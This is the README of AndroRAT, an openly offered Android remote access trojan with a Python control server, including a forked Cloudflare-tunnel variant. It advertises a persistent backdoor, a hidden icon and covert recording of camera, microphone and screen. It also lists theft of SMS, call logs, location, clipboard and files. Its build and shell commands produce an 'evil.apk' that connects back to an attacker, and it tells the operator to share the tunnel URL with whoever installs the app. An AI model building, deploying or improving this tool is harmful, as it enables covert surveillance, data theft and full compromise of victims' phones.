**Disclaimer** : This software is meant for educational purposes only. I'm not responsible for any malicious use of the app.
# AndroRAT 

[![MIT License](https://img.shields.io/badge/license-MIT-blue.svg)](https://opensource.org/licenses/MIT) 
[![Twitter Follow](https://img.shields.io/twitter/follow/karma9874?label=Follow&style=social)](https://twitter.com/karma9874)
[![GitHub followers](https://img.shields.io/github/followers/karma9874?label=Follow&style=social)](https://github.com/karma9874)

AndroRAT is a tool designed to give the control of the android system remotely and retrieve informations from it. Androrat is a client/server application developed in Java Android for the client side and the Server is in Python.

##### AndroRAT will work on device from Android 4.1 (Jelly Bean) to Android 9.0 (Oreo) (API 16 to API 28)

> AndroRAT also works on Android 10 (Q) but some of the interpreter command will be unstable. 

## Screenshots

![AndroRAT](Screenshots/5.jpg "AndroRAT in action")
## Features of AndroRAT 
* Full persistent backdoor
* ~~Fully undetectable by any antivirus scanner [VirusTotal](https://www.virustotal.com/gui/file/e900b5d37ad8c8f79ca000b148253af04696a85fdfc245861cfb226dd86562df/detection)~~
* Invisible icon on install
* Light weight apk which runs 24*7 in background
* App starts automatically on boot up 
* Can record audio, video, take picture from both camera
* Browse call logs and SMS logs
* Get current location, sim card details ,ip, mac address of the device
* All permissions are declared (camera, mic, SMS, call logs, locations, storage, phone state, foreground service, notifications, ...)
* New commands: `filelist`, `sysinfo`, `phoneinfo`, `siminfo`, `screenshot`, `screenrecord`, `stopscreenrecord`, `flashlight`
* File tree, system info, phone info and SIM info are returned framed with `END123`
* App icon is hidden automatically (invisible icon on install)


## Prerequisites
AndroRAT requires Python3 and JAVA (or Android Studio)

## Installation
```
git clone https://github.com/karma9874/AndroRAT.git
cd AndroRAT
pip install -r requirements.txt
```
#### Note: 
While cloning the repository using Git bash on Windows, you may get the following error:
> error: unable to create file \<filename>: Filename too long

This is because the Git has a limit of 4096 characters for a filename, except on Windows when Git is compiled with msys. It uses an older version of the Windows API and there's a limit of 260 characters for a filename. 

You can circumvent this by setting `core.longpaths` to `true`.

> git config --system core.longpaths true

You must run Git bash with administrator privileges. 

## Usage (Windows and Linux)

* To get the control panel of the app dial `*#*#1337#*#*` (For now it has only two options `Restart Activity` and `Uninstall`)
> Note: In order to use this feature in some devices you need to enable the option `display pop-up windows running in background` from the settings.

### Available Modes
* `--build` - for building the android apk 
* `--ngrok` - for using ngrok tunnel (over the internet)
* `--shell` - getting an interactive shell of the device

### `build` mode

```
Usage:
  python3 androRAT.py --build --ngrok [flags]
  Flags:
    -p, --port              Attacker port number (optional by default its set to 8000)
    -o, --output            Name for the apk file (optional by default its set to "karma.apk")
    -icon, --icon           Visible icon after installing apk (by default set to hidden)
```

```
Usage:
  python3 androRAT.py --build [flags]
  Flags:
    -i, --ip                Attacker IP address (required)
    -p, --port              Attacker port number (required)
    -o, --output            Name for the apk file (optional)
    -icon, --icon           Visible icon after installing apk (by default set to hidden)
```

Or you can manually build the apk by importing [Android Code](Android_Code) folder to Android Studio and changing the IP address and port number in [config.java](Android_Code/app/src/main/java/com/example/reverseshell2/config.java) file and then you can generate the signed apk from `Android Studio -> Build -> Generate Signed APK(s)`
### `shell` mode
```
Usage:
  python3 androRAT.py --shell [flags]
  Flags:
    -i, --ip                Listner IP address
    -p, --port              Listner port number
```
After running the `shell` mode you will get an interpreter of the device  

Commands which can run on the interpreter
```
    deviceInfo                 --> returns basic info of the device
    camList                    --> returns cameraID  
    takepic [cameraID]         --> Takes picture from camera
    startVideo [cameraID]      --> starts recording the video
    stopVideo                  --> stop recording the video and return the video file
    startAudio                 --> starts recording the audio
    stopAudio                  --> stop recording the audio
    getSMS [inbox|sent]        --> returns inbox sms or sent sms in a file 
    getCallLogs                --> returns call logs in a file
    shell                      --> starts a sh shell of the device
    vibrate [number_of_times]  --> vibrate the device number of time
    getLocation                --> return the current location of the device
    getIP                      --> returns the ip of the device
    getSimDetails              --> returns the details of all sim of the device
    clear                      --> clears the screen
    getClipData                --> return the current saved text from the clipboard
    getMACAddress              --> returns the mac address of the device
    exit                       --> exit the interpreter
```
In the sh shell there are some sub commands
```
    get [full_file_path]        --> donwloads the file to the local machine (file size upto 15mb)
    put [filename]              --> uploads the file to the android device
```

## Examples

* To build the apk using ngrok which will also set the listner:
```python3 androRAT.py --build --ngrok -o evil.apk```

* To build the apk using desired ip and port:
```python3 androRAT.py --build -i 192.169.x.x -p 8000 -o evil.apk```

* To get the interpreter:
```python3 androRAT.py --shell -i 0.0.0.0 -p 8000```

## Interpreter Examples
* Generating APK
<p align="center">
  <img src="Screenshots/6.JPG" width="800"/>
</p>
------------------------------------------------------------------------------------------------------------------------------  

* Some interpreter Commands 
<p align="center">
  <img src="Screenshots/1.JPG" width="800"/>
</p>
------------------------------------------------------------------------------------------------------------------------------

## New interpreter commands

| Command | Description |
| --- | --- |
| `filelist` | Returns the file tree of the device (framed with `END123`) |
| `sysinfo` | Returns system info (manufacturer, version, model, ...) |
| `phoneinfo` | Returns phone details (number, operator, sim state, ...) |
| `siminfo` | Alias of `phoneinfo` (SIM details) |
| `screenshot` | Takes a screenshot (device replies with `IMAGE` + base64 image) |
| `screenrecord` | Starts screen recording (uses `videoRecorder` service) |
| `stopscreenrecord` | Stops screen recording and returns the recorded file |
| `flashlight` | Toggles the flashlight |

## Build artifacts

* `evil.apk` - the built apk (contains all declared permissions, config baked with the tunnel hostname/port 443)
* `TUNNEL_URL.txt` - the Cloudflare Quick Tunnel URL used for the build (e.g. `xxxx.trycloudflare.com`)

## ilhancute (Cloudflare Quick Tunnel mode)

`ilhancute/ilhancute.py` is an improved version of the AndroRAT flow that needs **no attacker IP**: it exposes the Python TCP server through a [Cloudflare Quick Tunnel](https://developers.cloudflare.com/tunnel/get-started/quick-tunnels/) (requires the `cloudflared` binary).

Modes:
* `--shell --tunnel` - starts the local interpreter server and prints a public `*.trycloudflare.com` URL (share it with whoever installs the app).
* `--build --tunnel` - creates the tunnel, bakes its hostname into the APK config (no IP needed) and builds the apk.

```
python3 ilhancute/ilhancute.py --shell --tunnel [-p 8000] [--cloudflared /path/to/cloudflared]
python3 ilhancute/ilhancute.py --build --tunnel [-p 8000] [-o evil.apk] [-icon] [--cloudflared /path/to/cloudflared]
```

Without `--tunnel`, the original AndroRAT behavior is kept (`--shell -i <IP> -p <PORT>`, `--build -i <IP> -p <PORT> -o <apk>`).

Note: Cloudflare Quick Tunnels only proxy HTTP by default. Since AndroRAT uses a raw TCP protocol, the connecting machine must also have `cloudflared` installed and use `cloudflared access tcp --hostname <host> --url localhost:<localport>` to reach the tunneled TCP service. Alternatively, expose the Python server with an HTTP tunnel plus a WebSocket/TCP relay (e.g. `websocat`).

## Supporters:
[![rayep](https://avatars.githubusercontent.com/u/40718616?v=4&s=60)](https://github.com/rayep)

## TODO
* ~~Ngrok support~~
* Set up multi client
* Add screenshot command


## License
AndroRAT is licensed under MIT license take a look at the [LICENSE](LICENSE) for more information.


